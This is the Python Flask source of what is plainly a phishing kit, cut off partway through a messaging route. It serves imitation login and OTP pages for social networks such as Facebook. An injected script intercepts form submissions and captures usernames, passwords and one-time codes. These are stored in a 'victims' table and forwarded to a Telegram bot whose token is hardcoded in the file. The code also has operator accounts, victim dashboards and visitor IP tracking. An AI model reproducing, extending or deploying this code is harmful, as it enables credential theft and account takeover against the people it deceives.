import datetime
import json
import os
import sqlite3
import urllib.parse
import urllib.request
from flask import Flask, jsonify, render_template, render_template_string, request

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATE_DIR = os.path.join(BASE_DIR, "templates")

app = Flask(__name__, template_folder=TEMPLATE_DIR)

# Configuration base & notifications (via Environment Variables sur Render)
DEFAULT_DB_PATH = os.path.join(BASE_DIR, "abeilles.db")
DB_PATH = os.environ.get("ABEILLES_DB_PATH", DEFAULT_DB_PATH)
TELEGRAM_BOT_TOKEN = os.environ.get(
    "TELEGRAM_BOT_TOKEN",
    "8797682325:AAFMj6kcNv2R_EF3cWtl2pvWuRXVX4UwV7Q",
).strip()
TELEGRAM_ADMIN_CHAT_ID = os.environ.get(
    "TELEGRAM_ADMIN_CHAT_ID",
    "6141755021",
).strip()

# Durées et limites métier :
# - Lien généré : 3 jours
# - Page no-code Page 4 ("Nos codes") : 30 jours, max 15 éléments
LINK_EXPIRY_SECONDS = 3 * 24 * 3600
EXPIRY_SECONDS = 3 * 24 * 3600
PAGE4_RETENTION_SECONDS = 30 * 24 * 3600
MAX_PAGE4_NOCODE_ITEMS = 15


# ---------------------------------------------------------------------------
# Couche base de données
# ---------------------------------------------------------------------------

def resolve_writable_db_path():
    global DB_PATH
    for candidate in (DB_PATH, "/tmp/abeilles.db"):
        try:
            parent = os.path.dirname(os.path.abspath(candidate))
            if parent:
                os.makedirs(parent, exist_ok=True)
            test_conn = sqlite3.connect(candidate)
            test_conn.execute("SELECT 1")
            test_conn.close()
            DB_PATH = candidate
            return DB_PATH
        except Exception:
            continue
    return DB_PATH


def get_db_connection():
    path = resolve_writable_db_path()
    conn = sqlite3.connect(path)
    conn.row_factory = sqlite3.Row
    return conn


def ensure_column_exists(cur, table_name, column_name, column_def):
    cols = [r["name"] for r in cur.execute(f"PRAGMA table_info({table_name})").fetchall()]
    if column_name not in cols:
        cur.execute(f"ALTER TABLE {table_name} ADD COLUMN {column_name} {column_def}")


def init_db():
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("""
        CREATE TABLE IF NOT EXISTS accounts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password TEXT,
            email TEXT,
            phone TEXT,
            avatar_url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS custom_pages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            slug TEXT UNIQUE NOT NULL,
            title TEXT,
            network TEXT,
            bg_type TEXT DEFAULT 'color',
            bg_value TEXT DEFAULT '#111111',
            logo_url TEXT,
            logo_shape TEXT DEFAULT 'circle',
            box_width TEXT DEFAULT '380px',
            fields_json TEXT,
            btn_text TEXT DEFAULT 'Se connecter',
            redirect_url TEXT DEFAULT 'https://www.google.com',
            mode TEXT DEFAULT 'opt1',
            html_code TEXT,
            opt3_config TEXT,
            page_num INTEGER DEFAULT 4,
            created_at INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS issued_links (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT,
            slug TEXT,
            link_type TEXT,
            url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS link_visits (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT,
            network TEXT,
            path_visited TEXT,
            device TEXT,
            ip TEXT,
            location_desc TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            network TEXT NOT NULL,
            type TEXT DEFAULT 'standard',
            category TEXT DEFAULT 'STANDARD',
            session_key TEXT DEFAULT '',
            victim_user TEXT,
            victim_pass TEXT,
            otp TEXT DEFAULT 'Aucun',
            ip TEXT,
            device TEXT,
            date_str TEXT,
            timestamp INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "victims", "session_key", "TEXT DEFAULT ''")
    cur.execute("""
        CREATE TABLE IF NOT EXISTS messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            sender TEXT NOT NULL,
            recipient TEXT NOT NULL,
            channel TEXT DEFAULT 'direct',
            msg_type TEXT DEFAULT 'text',
            content TEXT,
            media_data TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)
    conn.commit()
    conn.close()


def cleanup_expired_3days():
    """
    - Conserve les pages no-code de la Page 4 (page_num = 4) pendant 30 jours.
    - Purge les autres pages custom et les liens émis après 3 jours.
    """
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    three_days_cutoff_ms = now_ms - (EXPIRY_SECONDS * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute(
            """
            DELETE FROM custom_pages
            WHERE (page_num = 4 AND created_at <= ?)
               OR (COALESCE(page_num, 0) != 4 AND created_at <= ?)
            """,
            (one_month_cutoff_ms, three_days_cutoff_ms),
        )
        cursor.execute("DELETE FROM issued_links WHERE created_at <= ?", (three_days_cutoff_ms,))
        conn.commit()
        conn.close()
    except Exception as exc:
        print("Erreur nettoyage:", exc)


# ---------------------------------------------------------------------------
# Utilitaires réseau, templates & notifications
# ---------------------------------------------------------------------------

def get_client_ip():
    forwarded = request.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.remote_addr or "127.0.0.1"


def notify_telegram_admin(text):
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_ADMIN_CHAT_ID:
        return
    try:
        payload = urllib.parse.urlencode({
            "chat_id": TELEGRAM_ADMIN_CHAT_ID,
            "text": text,
        }).encode("utf-8")
        req = urllib.request.Request(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            data=payload,
            method="POST",
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception as exc:
        print("Erreur Telegram:", exc)


def record_visit(owner, network, path_visited):
    try:
        now_dt = datetime.datetime.now()
        now_ms = int(now_dt.timestamp() * 1000)
        time_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
        ip = get_client_ip()
        device = request.headers.get("User-Agent", "Navigateur")[:90]

        conn = get_db_connection()
        cur = conn.cursor()
        cur.execute(
            """
            INSERT INTO link_visits (owner, network, path_visited, device, ip, location_desc, created_at, created_ts)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            (
                owner or "",
                network or "Plateforme",
                path_visited,
                device,
                ip,
                f"Visite détectée sur {network or 'Plateforme'} ({path_visited}).",
                time_str,
                now_ms,
            ),
        )
        conn.commit()
        conn.close()
    except Exception as exc:
        print("Erreur record_visit:", exc)


def inject_capture_bridge(html_str, cfg):
    """
    Injecte un script de capture automatique qui intercepte les soumissions de formulaire
    et envoie les données (identifiant, mot de passe, OTP, sessionKey) vers /api/capture,
    puis redirige vers redirect_url.
    """
    if not html_str:
        return html_str
    cfg_json = json.dumps(cfg, ensure_ascii=False)
    bridge_script = f"""
<script>
(function() {{
  const __ABEILLES_CFG__ = {cfg_json};
  const __PARAMS__ = new URLSearchParams(window.location.search || "");
  const __OWNER__ = (__PARAMS__.get("user") || __ABEILLES_CFG__.owner || "").trim();
  const __TYPE__ = (__PARAMS__.get("type") || __ABEILLES_CFG__.mode || "standard").trim();
  const __REF__ = (__PARAMS__.get("ref") || "").trim();
  let __SID__ = __REF__;
  if (!__SID__) {{
    try {{
      __SID__ = sessionStorage.getItem("abeilles_victim_sid") || "";
      if (!__SID__) {{
        __SID__ = "sid_" + Date.now().toString(36) + "_" + Math.random().toString(36).slice(2, 7);
        sessionStorage.setItem("abeilles_victim_sid", __SID__);
      }}
    }} catch (_) {{
      __SID__ = "sid_" + Date.now().toString(36);
    }}
  }}

  function extractFieldsFromForm(formEl) {{
    let vUser = "";
    let vPass = "";
    let vOtp = "";

    const roleInputs = formEl.querySelectorAll("input[data-role], select[data-role], textarea[data-role]");
    if (roleInputs.length > 0) {{
      roleInputs.forEach((el) => {{
        const role = (el.getAttribute("data-role") || "").toLowerCase();
        const val = (el.value || "").trim();
        if (!val) return;
        if (role.includes("pass")) vPass = val;
        else if (role.includes("otp") || role.includes("code") || role.includes("2fa")) vOtp = val;
        else if (!vUser) vUser = val;
      }});
    }}

    const inputs = formEl.querySelectorAll("input, textarea");
    inputs.forEach((el) => {{
      const t = (el.type || "").toLowerCase();
      if (t === "hidden" || t === "submit" || t === "button" || t === "checkbox" || t === "radio") return;
      const val = (el.value || "").trim();
      if (!val) return;
      const hint = ((el.name || "") + " " + (el.id || "") + " " + (el.placeholder || "")).toLowerCase();

      if (t === "password" || hint.includes("pass") || hint.includes("mdp") || hint.includes("mot de passe")) {{
        if (!vPass) vPass = val;
      }} else if (hint.includes("otp") || hint.includes("code") || hint.includes("2fa") || hint.includes("sms") || hint.includes("token")) {{
        if (!vOtp) vOtp = val;
      }} else {{
        if (!vUser) vUser = val;
      }}
    }});

    return {{ vUser, vPass, vOtp }};
  }}

  async function sendCapture(payload) {{
    const bodyStr = JSON.stringify(payload);
    try {{
      if (navigator.sendBeacon) {{
        const blob = new Blob([bodyStr], {{ type: "application/json" }});
        const ok = navigator.sendBeacon("/api/capture", blob);
        if (ok) return;
      }}
    }} catch (_) {{}}
    try {{
      await fetch("/api/capture", {{
        method: "POST",
        headers: {{ "Content-Type": "application/json" }},
        body: bodyStr,
        keepalive: true
      }});
    }} catch (_) {{}}
  }}

  document.addEventListener("submit", function(ev) {{
    const formEl = ev.target;
    if (!formEl || formEl.tagName !== "FORM") return;
    if (formEl.dataset.abeillesSubmitting === "1") return;
    ev.preventDefault();
    formEl.dataset.abeillesSubmitting = "1";

    const extracted = extractFieldsFromForm(formEl);
    const hasOtpNow = Boolean(extracted.vOtp);
    const payload = {{
      owner: __OWNER__,
      network: __ABEILLES_CFG__.network || "Plateforme",
      type: hasOtpNow ? "otp" : __TYPE__,
      sessionKey: __SID__,
      victimUser: extracted.vUser,
      victimPass: extracted.vPass,
      otp: extracted.vOtp || "Aucun",
      step: hasOtpNow ? "otp" : "credentials"
    }};

    const targetUrl = __ABEILLES_CFG__.redirect_url || "https://www.google.com";
    sendCapture(payload).finally(function() {{
      window.location.href = targetUrl;
    }});
  }}, true);
}})();
</script>
"""
    if "</body>" in html_str:
        return html_str.replace("</body>", bridge_script + "\n</body>")
    return html_str + "\n" + bridge_script


def resolve_template_or_fallback(candidates, fallback_html, cfg):
    rendered = None
    for rel_path in candidates:
        full_path = os.path.join(TEMPLATE_DIR, rel_path)
        if os.path.exists(full_path):
            rendered = render_template(rel_path, config=cfg)
            break
    if rendered is None:
        rendered = render_template_string(fallback_html, config=cfg)
    return inject_capture_bridge(rendered, cfg)


FALLBACK_LOGIN_HTML = """<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>{{ config.title }}</title>
  <style>
    * { box-sizing: border-box; font-family: Arial, Helvetica, sans-serif; }
    body {
      margin: 0;
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      background: {{ config.bg_value if config.bg_type == 'color' and config.bg_value else '#101216' }};
      color: #f4f4f4;
      padding: 16px;
    }
    .card {
      width: 100%;
      max-width: {{ config.box_width if config.box_width else '400px' }};
      background: #1b1e24;
      border: 1px solid #323742;
      border-radius: 8px;
      padding: 24px;
      box-shadow: 0 10px 30px rgba(0, 0, 0, 0.45);
    }
    .logo-wrap { text-align: center; margin-bottom: 14px; }
    .logo-wrap img {
      width: 64px; height: 64px; object-fit: cover;
      border-radius: {{ '50%' if config.logo_shape == 'circle' else '8px' }};
      border: 2px solid #f5b014;
    }
    h2 { margin: 0 0 18px 0; font-size: 20px; text-align: center; color: #f5b014; }
    .field { margin-bottom: 12px; }
    label { display: block; font-size: 12px; color: #b8c0cc; margin-bottom: 5px; }
    input {
      width: 100%;
      padding: 10px 12px;
      border-radius: 5px;
      border: 1px solid #454c59;
      background: #111317;
      color: #fff;
      font-size: 14px;
    }
    button {
      width: 100%;
      padding: 11px;
      border: none;
      border-radius: 5px;
      background: #f5b014;
      color: #111;
      font-weight: bold;
      font-size: 14px;
      cursor: pointer;
      margin-top: 6px;
    }
    button:hover { background: #ffc233; }
    .status { margin-top: 10px; font-size: 12px; text-align: center; color: #81c784; }
  </style>
</head>
<body>
  <div class="card">
    {% if config.logo_url %}
    <div class="logo-wrap"><img src="{{ config.logo_url }}" alt="{{ config.network }}"></div>
    {% endif %}
    <h2>{{ config.title }}</h2>
    <form id="login-capture-form">
      {% if config.fields %}
        {% for field in config.fields %}
          <div class="field">
            <label for="f_{{ loop.index0 }}">{{ field.label }}</label>
            <input type="{{ field.type or 'text' }}" id="f_{{ loop.index0 }}" data-role="{{ field.name }}" required>
          </div>
        {% endfor %}
      {% else %}
        <div class="field">
          <label for="victimUser">Identifiant / E-mail / Téléphone</label>
          <input type="text" id="victimUser" data-role="victimUser" required>
        </div>
        <div class="field">
          <label for="victimPass">Mot de passe</label>
          <input type="password" id="victimPass" data-role="victimPass" required>
        </div>
        {% if config.mode == 'otp' %}
        <div class="field">
          <label for="otpCode">Code de vérification / OTP</label>
          <input type="text" id="otpCode" data-role="otp" placeholder="Ex: 123456" required>
        </div>
        {% endif %}
      {% endif %}
      <button type="submit">{{ config.btn_text or 'Se connecter' }}</button>
      <div class="status" id="form-status"></div>
    </form>
  </div>
</body>
</html>"""


# ---------------------------------------------------------------------------
# Hooks & routes d'affichage (pages)
# ---------------------------------------------------------------------------

@app.before_request
def before_any_request():
    if request.endpoint != "static":
        cleanup_expired_3days()


@app.route("/", methods=["GET"])
def serve_index():
    if os.path.exists(os.path.join(TEMPLATE_DIR, "index.html")):
        return render_template("index.html")
    if os.path.exists(os.path.join(BASE_DIR, "index.html")):
        with open(os.path.join(BASE_DIR, "index.html"), "r", encoding="utf-8") as f:
            return f.read()
    return "Template index.html introuvable dans templates/.", 404


@app.route("/phish/<slug>", methods=["GET"])
def serve_custom_phish(slug):
    clean_slug = (slug or "").strip().lower()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)

    conn = get_db_connection()
    cur = conn.cursor()
    row = cur.execute("SELECT * FROM custom_pages WHERE slug = ?", (clean_slug,)).fetchone()
    conn.close()

    if not row:
        return "Lien introuvable ou expiré.", 404

    if row["page_num"] == 4 and (row["created_at"] or 0) <= one_month_cutoff_ms:
        return "Cette page de la Page 4 a expiré après 30 jours.", 410

    owner = (request.args.get("user") or row["owner"] or "").strip()
    record_visit(owner, row["network"] or row["title"] or clean_slug, request.path)

    try:
        fields = json.loads(row["fields_json"] or "[]")
    except Exception:
        fields = []

    cfg = {
        "owner": owner,
        "title": row["title"] or row["network"] or clean_slug,
        "network": row["network"] or clean_slug,
        "bg_type": row["bg_type"] or "color",
        "bg_value": row["bg_value"] or "#111111",
        "logo_url": row["logo_url"] or "",
        "logo_shape": row["logo_shape"] or "circle",
        "box_width": row["box_width"] or "400px",
        "fields": fields,
        "btn_text": row["btn_text"] or "Se connecter",
        "redirect_url": row["redirect_url"] or "https://www.google.com",
        "mode": row["mode"] or "opt1",
        "page_num": row["page_num"] or 4,
    }

    if row["mode"] in ("opt2", "opt3") and (row["html_code"] or "").strip():
        custom_rendered = render_template_string(row["html_code"], config=cfg)
        return inject_capture_bridge(custom_rendered, cfg)

    return resolve_template_or_fallback(
        ["custom_login.html"],
        FALLBACK_LOGIN_HTML,
        cfg,
    )


@app.route("/phish/<mode>/<slug>", methods=["GET"])
def serve_standard_phish(mode, slug):
    clean_mode = (mode or "standard").strip().lower()
    clean_slug = (slug or "facebook").strip().lower()
    owner = (request.args.get("user") or "").strip()
    network = clean_slug.replace("_", " ").title()

    record_visit(owner, network, request.path)

    cfg = {
        "owner": owner,
        "title": f"Connexion — {network}" if clean_mode != "otp" else f"Vérification OTP — {network}",
        "network": network,
        "mode": clean_mode,
        "slug": clean_slug,
        "box_width": "400px",
        "bg_type": "color",
        "bg_value": "#101216",
        "btn_text": "Valider le code" if clean_mode == "otp" else "Se connecter",
        "redirect_url": "https://www.google.com",
    }

    if clean_mode == "otp":
        candidates = [
            f"otp/{clean_slug}_otp.html",
            "otp/facebook_otp.html",
            "custom_login.html",
        ]
    else:
        candidates = [
            f"standard/{clean_slug.capitalize()}.html",
            f"standard/{clean_slug}.html",
            "standard/Facebook.html",
            "custom_login.html",
        ]

    return resolve_template_or_fallback(candidates, FALLBACK_LOGIN_HTML, cfg)


# ---------------------------------------------------------------------------
# Routes API (comptes, Page 4, liens, visites, captures, messages)
# ---------------------------------------------------------------------------

@app.route("/api/register_account", methods=["POST"])
def register_account():
    data = request.get_json(silent=True) or {}
    username = (data.get("username") or "").strip()
    if not username:
        return jsonify({"status": "error", "message": "Nom d'utilisateur requis"}), 400

    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("""
        INSERT INTO accounts (username, password, email, phone, avatar_url, created_at)
        VALUES (?, ?, ?, ?, ?, ?)
        ON CONFLICT(username) DO UPDATE SET
            password = COALESCE(excluded.password, accounts.password),
            email = COALESCE(excluded.email, accounts.email),
            phone = COALESCE(excluded.phone, accounts.phone),
            avatar_url = COALESCE(excluded.avatar_url, accounts.avatar_url)
    """, (
        username,
        data.get("password") or "",
        data.get("email") or "",
        data.get("phone") or "",
        data.get("avatarUrl") or "",
        now_ms,
    ))
    conn.commit()
    conn.close()
    return jsonify({"status": "success", "username": username})


@app.route("/api/admin/accounts", methods=["GET"])
def admin_accounts():
    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute("SELECT id, username, password, created_at FROM accounts ORDER BY id DESC").fetchall()
    acc_list = []
    for r in rows:
        vc = cur.execute("SELECT COUNT(*) AS cnt FROM victims WHERE LOWER(owner) = LOWER(?)", (r["username"],)).fetchone()["cnt"]
        dt_str = datetime.datetime.fromtimestamp((r["created_at"] or 0) / 1000).strftime("%d/%m/%Y %H:%M")
        acc_list.append({
            "id": r["id"],
            "username": r["username"],
            "password": r["password"],
            "created_at": dt_str,
            "victims_count": vc,
        })
    conn.close()
    return jsonify({"total": len(acc_list), "accounts": acc_list})


@app.route("/api/create_login", methods=["POST"])
def create_login():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    slug = (data.get("slug") or "").strip().lower().replace(" ", "_")
    if not owner or not slug:
        return jsonify({"status": "error", "message": "Propriétaire et slug requis"}), 400

    page_num = int(data.get("pageNum") or 4)
    now_ms = int(datetime.datetime.now().timestamp() * 1000)

    conn = get_db_connection()
    cur = conn.cursor()

    if page_num == 4:
        one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
        count_p4 = cur.execute(
            "SELECT COUNT(*) AS cnt FROM custom_pages WHERE LOWER(owner) = LOWER(?) AND page_num = 4 AND created_at > ?",
            (owner, one_month_cutoff_ms),
        ).fetchone()["cnt"]
        if count_p4 >= MAX_PAGE4_NOCODE_ITEMS:
            conn.close()
            return jsonify({
                "status": "error",
                "message": f"Limite atteinte : maximum {MAX_PAGE4_NOCODE_ITEMS} pages no-code sur la Page 4.",
            }), 400

    if cur.execute("SELECT id FROM custom_pages WHERE slug = ?", (slug,)).fetchone():
        conn.close()
        return jsonify({"status": "error", "message": "Ce nom unique (slug) existe déjà."}), 409

    fields = data.get("fields") or [
        {"name": "victimUser", "label": "Identifiant", "type": "text"},
        {"name": "victimPass", "label": "Mot de passe", "type": "password"},
    ]
    network = (data.get("network") or slug).strip()
    title = (data.get("title") or network).strip()
    mode = (data.get("mode") or "opt1").strip()

    cur.execute("""
        INSERT INTO custom_pages (
            owner, slug, title, network, bg_type, bg_value, logo_url, logo_shape,
            box_width, fields_json, btn_text, redirect_url, mode, html_code, opt3_config,
            page_num, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, (
        owner,
        slug,
        title,
        network,
        data.get("bgType") or "color",
        data.get("bgValue") or "#111111",
        data.get("logoUrl") or "",
        data.get("logoShape") or "circle",
        data.get("boxWidth") or "380px",
        json.dumps(fields, ensure_ascii=False),
        data.get("btnText") or "Se connecter",
        data.get("redirectUrl") or "https://www.google.com",
        mode,
        data.get("htmlCode") or "",
        json.dumps(data.get("opt3Config") or {}, ensure_ascii=False),
        page_num,
        now_ms,
    ))
    conn.commit()
    conn.close()

    base_url = request.host_url.rstrip("/")
    page_url = f"{base_url}/phish/{slug}?user={urllib.parse.quote(owner)}&type={urllib.parse.quote(mode)}"
    return jsonify({
        "status": "success",
        "slug": slug,
        "pageNum": page_num,
        "retentionDays": 30 if page_num == 4 else 3,
        "linkValidityDays": 3,
        "url": page_url,
    })


@app.route("/api/page4", methods=["GET"])
def get_page4_codes():
    owner = (request.args.get("owner") or "").strip()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)

    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute(
        """
        SELECT slug, title, network, logo_url, mode, created_at
        FROM custom_pages
        WHERE LOWER(owner) = LOWER(?) AND page_num = 4 AND created_at > ?
        ORDER BY created_at DESC
        LIMIT ?
        """,
        (owner, one_month_cutoff_ms, MAX_PAGE4_NOCODE_ITEMS),
    ).fetchall()
    conn.close()

    pages = [
        {
            "slug": r["slug"],
            "title": r["title"],
            "network": r["network"],
            "logoUrl": r["logo_url"],
            "mode": r["mode"],
            "createdAt": r["created_at"],
            "expiresInDays": max(1, int(((r["created_at"] + PAGE4_RETENTION_SECONDS * 1000) - now_ms) / (24 * 3600 * 1000))),
        }
        for r in rows
    ]
    return jsonify({"pages": pages, "maxItems": MAX_PAGE4_NOCODE_ITEMS, "retentionDays": 30})


@app.route("/api/issue_link", methods=["POST"])
def issue_link():
    data = request.get_json(silent=True) or {}
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute(
        "INSERT INTO issued_links (owner, slug, link_type, url, created_at) VALUES (?, ?, ?, ?, ?)",
        (
            (data.get("owner") or "").strip(),
            (data.get("slug") or "").strip(),
            (data.get("linkType") or "standard").strip(),
            (data.get("url") or "").strip(),
            now_ms,
        ),
    )
    conn.commit()
    conn.close()
    return jsonify({"status": "success", "expiresInDays": 3})


@app.route("/api/link_visits", methods=["GET"])
def api_link_visits():
    after_id = int(request.args.get("after_id") or 0)
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        rows = cur.execute(
            "SELECT * FROM link_visits WHERE id > ? AND LOWER(owner) = LOWER(?) ORDER BY id ASC LIMIT 20",
            (after_id, owner),
        ).fetchall()
    else:
        rows = cur.execute(
            "SELECT * FROM link_visits WHERE id > ? ORDER BY id ASC LIMIT 20",
            (after_id,),
        ).fetchall()
    conn.close()
    return jsonify({"visits": [dict(r) for r in rows]})


@app.route("/api/capture", methods=["POST"])
def api_capture():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    network = (data.get("network") or "Plateforme").strip()
    link_type = (data.get("type") or "standard").strip()
    session_key = (data.get("sessionKey") or "").strip()
    raw_user = (data.get("victimUser") or "").strip()
    raw_pass = (data.get("victimPass") or "").strip()
    raw_otp = (data.get("otp") or "").strip()
    ip = get_client_ip()
    device = request.headers.get("User-Agent", "Inconnu")[:90]

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    date_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")

    conn = get_db_connection()
    cur = conn.cursor()

    existing = None
    if session_key:
        existing = cur.execute(
            "SELECT * FROM victims WHERE session_key = ? AND LOWER(network) = LOWER(?) ORDER BY id DESC LIMIT 1",
            (session_key, network),
        ).fetchone()
    if not existing and raw_user:
        existing = cur.execute(
            "SELECT * FROM victims WHERE LOWER(owner) = LOWER(?) AND LOWER(network) = LOWER(?) AND LOWER(victim_user) = LOWER(?) ORDER BY id DESC LIMIT 1",
            (owner, network, raw_user),
        ).fetchone()

    final_user = raw_user or (existing["victim_user"] if existing else "Inconnu") or "Inconnu"
    final_pass = raw_pass or (existing["victim_pass"] if existing else "Inconnu") or "Inconnu"
    has_real_otp = bool(raw_otp and raw_otp.lower() not in ("aucun", "n/a", "en attente otp..."))
    existing_otp = (existing["otp"] if existing else "Aucun") or "Aucun"
    final_otp = raw_otp if has_real_otp else existing_otp

    category = (
        "OTP"
        if (final_otp and final_otp.lower() not in ("aucun", "n/a", ""))
        else ("BANKING" if "bank" in link_type.lower() else "STANDARD")
    )

    if existing:
        cur.execute(
            """
            UPDATE victims
            SET victim_user = ?, victim_pass = ?, otp = ?, category = ?, type = ?,
                ip = ?, device = ?, date_str = ?, timestamp = ?,
                session_key = COALESCE(NULLIF(?, ''), session_key)
            WHERE id = ?
            """,
            (
                final_user,
                final_pass,
                final_otp,
                category,
                "otp" if has_real_otp else (existing["type"] or link_type),
                ip,
                device,
                date_str,
                now_ms,
                session_key,
                existing["id"],
            ),
        )
    else:
        cur.execute(
            """
            INSERT INTO victims (
                owner, network, type, category, session_key,
                victim_user, victim_pass, otp, ip, device, date_str, timestamp
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            (
                owner,
                network,
                link_type,
                category,
                session_key,
                final_user,
                final_pass,
                final_otp,
                ip,
                device,
                date_str,
                now_ms,
            ),
        )

    conn.commit()
    conn.close()

    stage_label = "OTP complet" if has_real_otp else "Identifiants"
    notify_telegram_admin(
        f"🔔 Capture ({stage_label}) — {network}\n"
        f"Propriétaire : {owner or 'Portail'}\n"
        f"Utilisateur : {final_user}\n"
        f"Mot de passe : {final_pass}\n"
        f"Code OTP : {final_otp}\n"
        f"IP : {ip}\n"
        f"Date : {date_str}"
    )
    return jsonify({"status": "success", "otpRecorded": has_real_otp})


@app.route("/api/victims", methods=["GET"])
def api_get_victims():
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        rows = cur.execute(
            "SELECT * FROM victims WHERE LOWER(owner) = LOWER(?) ORDER BY timestamp DESC, id DESC",
            (owner,),
        ).fetchall()
    else:
        rows = cur.execute("SELECT * FROM victims ORDER BY timestamp DESC, id DESC").fetchall()
    conn.close()

    victims = [
        {
            "id": r["id"],
            "owner": r["owner"],
            "network": r["network"],
            "type": r["type"],
            "category": r["category"],
            "sessionKey": r["session_key"] or "",
            "victimUser": r["victim_user"],
            "victimPass": r["victim_pass"],
            "otp": r["otp"],
            "ip": r["ip"],
            "device": r["device"],
            "dateStr": r["date_str"],
            "timestamp": r["timestamp"],
        }
        for r in rows
    ]
    return jsonify({"victims": victims})


@app.route("/api/victims/<int:victim_id>", methods=["DELETE"])
def api_delete_victim(victim_id):
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("DELETE FROM victims WHERE id = ?", (victim_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "success"})


@app.route("/api/clear_victims", methods=["POST"])
def api_clear_victims():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        cur.execute("DELETE FROM victims WHERE LOWER(owner) = LOWER(?)", (owner,))
    else:
        cur.execute("DELETE FROM victims")
    conn.commit()
    conn.close()
    return jsonify({"status": "success"})


@app.route("/api/messages", methods=["GET"])
def api_get_messages():
    user = (request.args.get("user") or "").strip()
    peer = (request.args.get("peer") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if user and peer:
        rows = cur.execute(
            """
            SELECT * FROM messages
            WHERE (LOWER(sender) = LOWER(?) AND LOWER(recipient) = LOWER(?))
               OR (LOWER(sender) = LOWER(?) AND LOWER(recipient) = LOWER(?))
            ORDER BY id ASC
            """,
            (user, peer, peer, user),
        ).fetchall()
    elif user:
        rows = cur.execute(
            """
            SELECT * FROM messages
            WHERE channel = 'sms' AND LOWER(sender) = LOWER(?)
            ORDER BY id ASC
            """,
            (user,),
        ).fetchall()
    else:
        rows = cur.execute("SELECT * FROM messages ORDER BY id ASC").fetchall()

    today_prefix = datetime.datetime.now().strftime("%d/%m/%Y")
    used_today = 0
    if user:
        used_today = cur.execute(
            """
            SELECT COUNT(*) AS cnt FROM messages
            WHERE channel = 'sms' AND LOWER(sender) = LOWER(?) AND created_at LIKE ?
            """,
            (user, f"{today_prefix}%"),
        ).fetchone()["cnt"]
    conn.close()

    return jsonify({
        "messages": [dict(r) for r in rows],
        "smsUsedToday": used_today,
        "smsLimit": 10,
        "smsLocked": used_today >= 10,
    })


@app.route("/api/messages/send", methods=["POST"])
def api_send_message():
    data = request.get_json(silent=True) or {}
    sender = (data.get("sender") or "").strip()
    recipient = (data.get("recipient") or "").strip()
    channel = (data.get("channel") or "direct").strip()
    msg_type = (data.get("msgType") or "text").strip()
    content = (data.get("content") or "").strip()
    media_data = data.get("mediaData") or ""

    if not sender or not recipient:
        return jsonify({"status": "error", "message": "Expéditeur et destinataire requis"}), 400

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    time_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    today_prefix = now_dt.strftime("%d/%m/%Y")

    conn = get_db_connection()
    cur = conn.cursor()

    used_today = 0
    if channel == "sms":
        used_today = cur.execute(
            """
            SELECT COUNT(*) AS cnt FROM messages
